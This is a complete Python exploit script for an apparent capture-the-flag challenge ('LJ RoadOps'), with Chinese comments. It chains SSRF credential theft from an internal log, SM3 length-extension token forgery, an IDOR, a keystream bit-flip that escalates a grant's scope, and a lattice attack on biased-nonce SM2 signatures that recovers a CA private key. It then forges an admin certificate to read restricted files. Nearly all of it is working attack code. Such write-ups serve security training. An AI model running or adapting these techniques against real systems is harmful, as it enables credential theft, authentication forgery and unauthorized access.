#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
路签失守 (LJ RoadOps) 完整 EXP

利用链：
1. /api/route/feed 的 SSRF + scheme-relative 跳转读取运营专网归档，获取 vendor_17 口令
2. 登录后对 /api/audit/query 返回的 token 做 SM3 长度扩展，伪造 JW-K21-044 站点 payload
3. 工单 IDOR 获取江湾站全部设备台账，筛选漏洞设备（firmware < 3.8.2 且 compat_mode=true）
4. 申请并自批验签协作 grant，利用固定 keystream 错位篡改 scope=summary -> scope=full
5. 导出 108 条漏洞设备 SM2 签名，利用部分 nonce (k < 2^252) 做格攻击恢复 CA 私钥
6. 用 CA 私钥伪造 dispatch_admin 证书，cert-login 后读取受限调度资料

用法：
    python exp.py
    python exp.py --base http://target.example --file-id YJ-2026-0194

说明：
- 本地 Python 若没有 fpylll，会自动通过 WSL 调用同一脚本的 --lattice-solve 模式完成格攻击，
  默认使用 WSL 发行版 Ubuntu（可用 --wsl-distro 或环境变量 LATTICE_WSL_DISTRO 修改）。
- 需要 Python 3.8+ 与 requests。
"""

import argparse
import base64
import json
import os
import re
import secrets
import struct
import subprocess
import sys
import tempfile
import time

BASE_DEFAULT = "http://target.example"

# ============================================================================
# SM3
# ============================================================================
SM3_IV = [
    0x7380166F, 0x4914B2B9, 0x172442D7, 0xDA8A0600,
    0xA96F30BC, 0x163138AA, 0xE38DEE4D, 0xB0FB0E4E,
]


def rol32(x, n):
    n %= 32
    if n == 0:
        return x & 0xFFFFFFFF
    return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF


def p0(x):
    return x ^ rol32(x, 9) ^ rol32(x, 17)


def p1(x):
    return x ^ rol32(x, 15) ^ rol32(x, 23)


def ff(x, y, z, j):
    return (x ^ y ^ z) if j < 16 else ((x & y) | (x & z) | (y & z))


def gg(x, y, z, j):
    return (x ^ y ^ z) if j < 16 else ((x & y) | ((~x) & z))


def sm3_compress(v, block):
    w = list(struct.unpack(">16I", block))
    for j in range(16, 68):
        w.append(p1(w[j - 16] ^ w[j - 9] ^ rol32(w[j - 3], 15))
                 ^ rol32(w[j - 13], 7) ^ w[j - 6])
    w1 = [w[j] ^ w[j + 4] for j in range(64)]
    a, b, c, d, e, f, g, h = v
    for j in range(64):
        t = 0x79CC4519 if j < 16 else 0x7A879D8A
        ss1 = rol32((rol32(a, 12) + e + rol32(t, j % 32)) & 0xFFFFFFFF, 7)
        ss2 = ss1 ^ rol32(a, 12)
        tt1 = (ff(a, b, c, j) + d + ss2 + w1[j]) & 0xFFFFFFFF
        tt2 = (gg(e, f, g, j) + h + ss1 + w[j]) & 0xFFFFFFFF
        d = c
        c = rol32(b, 9)
        b = a
        a = tt1
        h = g
        g = rol32(f, 19)
        f = e
        e = p0(tt2)
    return [x ^ y for x, y in zip(v, [a, b, c, d, e, f, g, h])]


def sm3(data: bytes) -> bytes:
    bitlen = len(data) * 8
    msg = data + b"\x80"
    msg += b"\x00" * ((56 - len(msg) % 64) % 64)
    msg += struct.pack(">Q", bitlen)
    v = SM3_IV[:]
    for i in range(0, len(msg), 64):
        v = sm3_compress(v, msg[i:i + 64])
    return struct.pack(">8I", *v)


def sm3_padlen(n):
    return 1 + ((56 - (n + 1) % 64) % 64) + 8


def sm3_length_extend(digest, orig_len, suffix):
    """以 digest=SM3(secret||orig_msg) 为状态，继续压缩 suffix。"""
    v = list(struct.unpack(">8I", digest))
    total = orig_len + sm3_padlen(orig_len)
    msg = suffix + b"\x80"
    msg += b"\x00" * ((56 - (total + len(suffix) + 1) % 64) % 64)
    msg += struct.pack(">Q", (total + len(suffix)) * 8)
    for i in range(0, len(msg), 64):
        v = sm3_compress(v, msg[i:i + 64])
    return struct.pack(">8I", *v)


# ============================================================================
# SM2 (sm2p256v1)
# ============================================================================
SM2_P = 0xFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF00000000FFFFFFFFFFFFFFFF
SM2_A = 0xFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF00000000FFFFFFFFFFFFFFFC
SM2_B = 0x28E9FA9E9D9F5E344D5A9E4BCF6509A7F39789F515AB8F92DDBCBD414D940E93
SM2_N = 0xFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFF7203DF6B21C6052B53BBF40939D54123
SM2_G = (
    0x32C4AE2C1F1981195F9904466A39C9948FE30BBFF2660BE1715A4589334C74C7,
    0xBC3736A2F4F6779C59BDCEE36B692153D0A9877CC62A474002DF32E52139F0A0,
)
CA_UID = b"TRAFFIC-CA-01"


def point_add(P, Q):
    if P is None:
        return Q
    if Q is None:
        return P
    x1, y1 = P
    x2, y2 = Q
    if x1 == x2 and (y1 + y2) % SM2_P == 0:
        return None
    if x1 == x2 and y1 == y2:
        lam = (3 * x1 * x1 + SM2_A) * pow(2 * y1, -1, SM2_P) % SM2_P
    else:
        lam = (y2 - y1) * pow((x2 - x1) % SM2_P, -1, SM2_P) % SM2_P
    x3 = (lam * lam - x1 - x2) % SM2_P
    y3 = (lam * (x1 - x3) - y1) % SM2_P
    return x3, y3


def point_mul(k, P=SM2_G):
    R = None
    while k:
        if k & 1:
            R = point_add(R, P)
        P = point_add(P, P)
        k >>= 1
    return R


def pub_from_hex(s):
    b = bytes.fromhex(s)
    return int.from_bytes(b[:32], "big"), int.from_bytes(b[32:], "big")


def za_digest(pub, uid=CA_UID):
    entl = (len(uid) * 8).to_bytes(2, "big")
    data = (
        entl + uid
        + SM2_A.to_bytes(32, "big") + SM2_B.to_bytes(32, "big")
        + SM2_G[0].to_bytes(32, "big") + SM2_G[1].to_bytes(32, "big")
        + pub[0].to_bytes(32, "big") + pub[1].to_bytes(32, "big")
    )
    return sm3(data)


def sm2_verify(pub, msg, sig, uid=CA_UID):
    if len(sig) != 64:
        return False
    r = int.from_bytes(sig[:32], "big")
    s = int.from_bytes(sig[32:], "big")
    if not (1 <= r < SM2_N and 1 <= s < SM2_N):
        return False
    t = (r + s) % SM2_N
    if t == 0:
        return False
    P = point_add(point_mul(s, SM2_G), point_mul(t, pub))
    if P is None:
        return False
    e = int.from_bytes(sm3(za_digest(pub, uid) + msg), "big")
    return (e + P[0]) % SM2_N == r


def sm2_sign(priv, pub, msg, uid=CA_UID):
    e = int.from_bytes(sm3(za_digest(pub, uid) + msg), "big")
    while True:
        k = secrets.randbelow(SM2_N - 1) + 1
        x1, _ = point_mul(k, SM2_G)
        r = (e + x1) % SM2_N
        if r == 0 or (r + k) % SM2_N == 0:
            continue
        s = (pow(1 + priv, -1, SM2_N) * (k - r * priv)) % SM2_N
        if s == 0:
            continue
        return r.to_bytes(32, "big") + s.to_bytes(32, "big")


def canonical_cert_message(cert):
    fields = [
        "issuer", "serial", "subject", "role", "station_scope",
        "not_before", "not_after", "public_key",
    ]
    lines = ["LJ-TRANSPORT-CERT/1"] + [f"{k}={cert[k]}" for k in fields]
    return "\n".join(lines).encode("utf-8")


# ============================================================================
# base64url helpers
# ============================================================================
def b64u_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64u_decode(text: str) -> bytes:
    pad = "=" * ((4 - len(text) % 4) % 4)
    return base64.urlsafe_b64decode(text + pad)


# ============================================================================
# Token 长度扩展
# ============================================================================
def forge_station_token(payload: bytes, tag: bytes, station_id: str,
                        secret_len: int = 32) -> str:
    suffix = b"&station_id=" + station_id.encode("utf-8")
    n = secret_len + len(payload)
    pad = b"\x80" + b"\x00" * ((56 - (n + 1) % 64) % 64) + struct.pack(">Q", n * 8)
    new_payload = payload + pad + suffix
    new_tag = sm3_length_extend(tag, n, suffix)
    return b64u_encode(new_payload) + "." + b64u_encode(new_tag)


# ============================================================================
# 格攻击：从 108 条部分 nonce 泄漏的 SM2 签名恢复 CA 私钥
# ============================================================================
def lattice_recover(sigs, expected_pub):
    """sigs: [(r, s), ...]，每条满足 k < 2^252。返回 CA 私钥。"""
    from fpylll import IntegerMatrix, LLL, BKZ

    n = SM2_N
    dlen = len(sigs)
    if dlen < 3:
        raise ValueError("not enough signatures")

    t = [(r + s) % n for r, s in sigs]
    u = [(-s) % n for _, s in sigs]
    inv_last = pow(t[-1], -1, n)

    tp, up = [], []
    for i in range(dlen - 1):
        a = t[i] * inv_last % n
        tp.append(a)
        up.append((u[i] - a * u[-1]) % n)

    w = 1 << 251
    up = [(v + w - a * w) % n for a, v in zip(tp, up)]

    dim = dlen + 1
    B = IntegerMatrix(dim, dim)
    for i in range(dlen - 1):
        B[i, i] = n
    for j in range(dlen - 1):
        B[dlen - 1, j] = tp[j]
        B[dlen, j] = (-up[j]) % n
    B[dlen - 1, dlen - 1] = 1
    B[dlen, dlen] = w

    t0 = time.time()
    LLL.reduction(B, delta=0.99, eta=0.51)
    print("[*] LLL done in %.1fs" % (time.time() - t0), flush=True)

    t0 = time.time()
    BKZ.reduction(B, BKZ.Param(block_size=40, max_loops=3))
    print("[*] BKZ done in %.1fs" % (time.time() - t0), flush=True)

    for i in range(dim):
        last = int(B[i, dim - 1])
        if last == 0 or last % w != 0:
            continue
        q = last // w
        if abs(q) != 1:
            continue
        sign = 1 if q > 0 else -1
        row = [int(B[i, j]) * sign for j in range(dim)]
        k0 = row[0] + w
        d_ca = (k0 - sigs[0][1]) * pow(t[0], -1, n) % n
        P = point_mul(d_ca, SM2_G)
        if P is not None and P[0] == expected_pub[0] and P[1] == expected_pub[1]:
            return d_ca

    raise RuntimeError("lattice attack failed: no valid CA private key found")


def have_fpylll():
    try:
        import fpylll  # noqa: F401
        return True
    except Exception:
        return False


def win_path_to_wsl(path):
    path = os.path.abspath(path)
    drive, rest = os.path.splitdrive(path)
    if re.match(r"^[A-Za-z]:$", drive):
        return "/mnt/" + drive[0].lower() + rest.replace("\\", "/")
    return path.replace("\\", "/")


def lattice_recover_via_wsl(sigs, ca_pub_hex, distro):
    in_fd, in_path = tempfile.mkstemp(prefix=".lattice_in_", suffix=".json", dir=os.getcwd())
    out_fd, out_path = tempfile.mkstemp(prefix=".lattice_out_", suffix=".json", dir=os.getcwd())
    os.close(in_fd)
    os.close(out_fd)
    try:
        with open(in_path, "w", encoding="utf-8") as f:
            json.dump({
                "sigs": [["%064x" % r, "%064x" % s] for r, s in sigs],
                "ca_public_key": ca_pub_hex,
            }, f)

        script_wsl = win_path_to_wsl(os.path.abspath(__file__))
        cmd = ["wsl"]
        if distro:
            cmd += ["-d", distro]
        cmd += [
            "--", "python3", script_wsl,
            "--lattice-solve", win_path_to_wsl(in_path), win_path_to_wsl(out_path),
        ]
        print("[*] delegating lattice step to WSL:", " ".join(cmd), flush=True)
        try:
            result = subprocess.run(cmd)
        except FileNotFoundError:
            raise RuntimeError("未找到 wsl 命令；请在本机安装 fpylll，或安装带 fpylll 的 WSL 发行版")
        if result.returncode != 0:
            raise RuntimeError(
                "WSL 格攻击失败（distro=%s）。请确认该发行版已安装 python3-fpylll" % distro
            )
        with open(out_path, "r", encoding="utf-8") as f:
            data = json.load(f)
        return int(data["d_ca"], 16)
    finally:
        for p in (in_path, out_path):
            try:
                os.remove(p)
            except OSError:
                pass


# ============================================================================
# 主利用流程
# ============================================================================
def run_exploit(args):
    import requests

    base = args.base.rstrip("/")
    sess = requests.Session()

    # ------------------------------------------------------------------
    # 1. SSRF 读取专网归档中的低权限凭据
    # ------------------------------------------------------------------
    print("[1] fetching credential log through SSRF...", flush=True)
    feed_url = (
        "http://nh01.station.lj/forward?to="
        "//127.0.0.1:8080/archive/credential-rotation-202610.log"
    )
    r = sess.get(base + "/api/route/feed", params={"url": feed_url}, timeout=20)
    r.raise_for_status()
    feed = r.json()
    body = feed.get("body")
    if not body and feed.get("body_b64"):
        body = base64.b64decode(feed["body_b64"]).decode("utf-8", "replace")
    m = re.search(r"account=vendor_17\b[^\r\n]*?password=([^\s]+)", body or "")
    if not m:
        raise RuntimeError("未能从归档日志中提取 vendor_17 口令")
    account, password = "vendor_17", m.group(1)
    print("[+] account=%s credential recovered" % account, flush=True)

    r = sess.post(base + "/api/auth/login", json={
        "account": account, "password": password,
    }, timeout=20)
    r.raise_for_status()
    print("[+] vendor login:", r.text.strip(), flush=True)

    # ------------------------------------------------------------------
    # 2. 获取 audit token 并做 SM3 长度扩展
    # ------------------------------------------------------------------
    print("[2] querying audit token and forging station payload...", flush=True)
    r = sess.post(base + "/api/audit/query", json={"flow": "", "result": ""}, timeout=20)
    r.raise_for_status()
    token = r.json()["token"]
    payload_b64, tag_b64 = token.split(".", 1)
    payload = b64u_decode(payload_b64)
    tag = b64u_decode(tag_b64)
    jw_sid = "JW-K21-044"
    jw_token = forge_station_token(payload, tag, jw_sid)
    print("[+] forged token for", jw_sid, flush=True)

    # ------------------------------------------------------------------
    # 3. 工单 IDOR 取江湾站全量设备台账
    # ------------------------------------------------------------------
    print("[3] creating work order and reading station devices via IDOR...", flush=True)
    r = sess.post(base + "/api/work-orders", json={
        "station_id": "LJ-NH01",
        "type": "设备证书异常",
        "device": "RSU-JW-312",
        "description": "设备证书状态复核",
    }, timeout=20)
    r.raise_for_status()
    wo = r.json()
    wid = wo.get("id") or wo.get("work_order_id") or wo.get("order_id")
    if not wid:
        raise RuntimeError("工单接口未返回 id: %s" % r.text)
    r = sess.get(base + "/api/work-orders/" + str(wid), timeout=20)
    r.raise_for_status()
    detail = r.json()
    devices = detail.get("station_devices") or []

    def ver_tuple(v):
        return tuple(int(x) for x in str(v).split("."))

    vuln_devices = sorted(
        d["device_id"] for d in devices
        if ver_tuple(d["firmware"]) < (3, 8, 2) and d.get("compat_mode") is True
    )
    print("[+] vulnerable devices (%d): %s" % (len(vuln_devices), vuln_devices), flush=True)
    if not vuln_devices:
        raise RuntimeError("未筛选到漏洞设备")

    # ------------------------------------------------------------------
    # 4. 伪造 scope=full 协作 grant
    # ------------------------------------------------------------------
    print("[4] requesting collaboration grant and tampering scope...", flush=True)
    r = sess.post(base + "/api/audit/collab", json={"token": jw_token}, timeout=20)
    r.raise_for_status()
    collab = r.json()
    cid = collab.get("id") or collab.get("request_id")
    if not cid:
        raise RuntimeError("创建协作申请失败: %s" % r.text)
    r = sess.post(base + "/api/audit/collab/%s/approve" % cid, json={}, timeout=20)
    r.raise_for_status()
    r = sess.get(base + "/api/audit/collab/%s" % cid, timeout=20)
    r.raise_for_status()
    grant = r.json()["grant"]

    C = b64u_decode(grant)
    old_tail = b"&hours=2&scope=summary"
    new_tail = b"&hours=2&scope=full"
    prefix = b"v=2&station_id=" + jw_sid.encode("utf-8")
    n = len(prefix)
    if len(C) < n + len(old_tail):
        raise RuntimeError("grant 长度异常: %d" % len(C))
    tail = bytes(C[n + i] ^ old_tail[i] ^ new_tail[i] for i in range(len(new_tail)))
    full_grant = b64u_encode(C[:n] + tail)
    print("[+] forged full-scope grant", flush=True)

    # ------------------------------------------------------------------
    # 5. 导出完整签名并恢复 CA 私钥
    # ------------------------------------------------------------------
    print("[5] exporting full audit records...", flush=True)
    r = sess.get(base + "/api/audit/export", params={
        "token": jw_token, "grant": full_grant,
    }, timeout=60)
    r.raise_for_status()
    export_data = r.json()
    records = export_data.get("records") or []
    print("[+] exported records:", len(records), flush=True)

    ca_cert = sess.get(base + "/api/pki/ca-cert", timeout=20).json()
    sample_cert = sess.get(base + "/api/pki/sample-cert", timeout=20).json()
    ca_pub = pub_from_hex(ca_cert["public_key"])

    # 校验样例证书，确认 CA 公钥与证书规范化消息格式
    if not sm2_verify(ca_pub, canonical_cert_message(sample_cert),
                      bytes.fromhex(sample_cert["signature"])):
        print("[!] warning: sample certificate verification failed", flush=True)

    vuln_set = set(vuln_devices)
    sigs = []
    for rec in records:
        if rec.get("device_id") not in vuln_set:
            continue
        sig = bytes.fromhex(rec["signature"])
        sigs.append((int.from_bytes(sig[:32], "big"), int.from_bytes(sig[32:], "big")))
    print("[+] vulnerable signatures:", len(sigs), flush=True)
    if not sigs:
        raise RuntimeError("没有导出到漏洞设备签名")

    if have_fpylll():
        print("[*] running lattice attack locally...", flush=True)
        d_ca = lattice_recover(sigs, ca_pub)
    else:
        d_ca = lattice_recover_via_wsl(sigs, ca_cert["public_key"], args.wsl_distro)

    P_ca = point_mul(d_ca, SM2_G)
    if P_ca is None or P_ca != ca_pub:
        raise RuntimeError("恢复出的 CA 私钥校验失败")
    print("[+] CA private key = %064x" % d_ca, flush=True)

    # ------------------------------------------------------------------
    # 6. 伪造高权限证书并登录后台读取受限文件
    # ------------------------------------------------------------------
    print("[6] forging dispatch_admin certificate...", flush=True)
    d_holder = secrets.randbelow(SM2_N - 2) + 1
    P_holder = point_mul(d_holder, SM2_G)
    holder_pub_hex = "%064x%064x" % P_holder

    cert = {
        "issuer": ca_cert.get("subject") or sample_cert.get("issuer") or "LJ-TEST-ICA-01",
        "serial": "LJ-DISPATCH-2026-0001",
        "subject": "dispatch_admin",
        "role": "LJ-DISPATCH-OPS",
        "station_scope": ca_cert.get("station_scope", "LJ-S0XX"),
        "not_before": sample_cert.get("not_before"),
        "not_after": sample_cert.get("not_after"),
        "public_key": holder_pub_hex,
    }
    msg = canonical_cert_message(cert)
    cert["signature"] = sm2_sign(d_ca, ca_pub, msg).hex()

    rv = sess.post(base + "/api/pki/verify", json={"certificate": cert}, timeout=20)
    print("[*] /api/pki/verify:", rv.status_code, rv.text[:300], flush=True)

    admin = requests.Session()
    r = admin.post(base + "/api/auth/cert-login", json={"certificate": cert}, timeout=20)
    r.raise_for_status()
    j = r.json()
    if not j.get("success"):
        raise RuntimeError("证书登录失败: %s" % r.text)
    print("[+] cert-login success:", j.get("message"), flush=True)

    r = admin.get(base + "/api/admin/files", timeout=20)
    r.raise_for_status()
    print("[+] accessible files:", r.text[:1000], flush=True)

    r = admin.get(base + "/api/admin/file", params={"id": args.file_id}, timeout=20)
    r.raise_for_status()
    print("[+] file response:", r.text, flush=True)
    m = re.search(r"flag\{[^}]+\}", r.text)
    if not m:
        raise RuntimeError("响应中未找到 flag")
    print("\n[+] FLAG: " + m.group(0), flush=True)
    return m.group(0)


def main():
    parser = argparse.ArgumentParser(description="路签失守 (LJ RoadOps) EXP")
    parser.add_argument("--base", default=os.environ.get("BASE_URL", BASE_DEFAULT),
                        help="目标地址")
    parser.add_argument("--file-id", default="YJ-2026-0194", help="受限文件 ID")
    parser.add_argument("--wsl-distro",
                        default=os.environ.get("LATTICE_WSL_DISTRO", "Ubuntu"),
                        help="用于格攻击的 WSL 发行版（默认 Ubuntu）")
    parser.add_argument("--lattice-solve", nargs=2, metavar=("IN_JSON", "OUT_JSON"),
                        help=argparse.SUPPRESS)
    args = parser.parse_args()

    # WSL 内部格攻击模式：不依赖 requests，只依赖 fpylll
    if args.lattice_solve:
        in_path, out_path = args.lattice_solve
        with open(in_path, "r", encoding="utf-8") as f:
            data = json.load(f)
        sigs = [(int(r, 16), int(s, 16)) for r, s in data["sigs"]]
        expected_pub = pub_from_hex(data["ca_public_key"])
        d_ca = lattice_recover(sigs, expected_pub)
        with open(out_path, "w", encoding="utf-8") as f:
            json.dump({"d_ca": "%064x" % d_ca}, f)
        print("[*] lattice solve wrote:", out_path, flush=True)
        return

    run_exploit(args)


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("[-] exploit failed:", exc, file=sys.stderr)
        raise
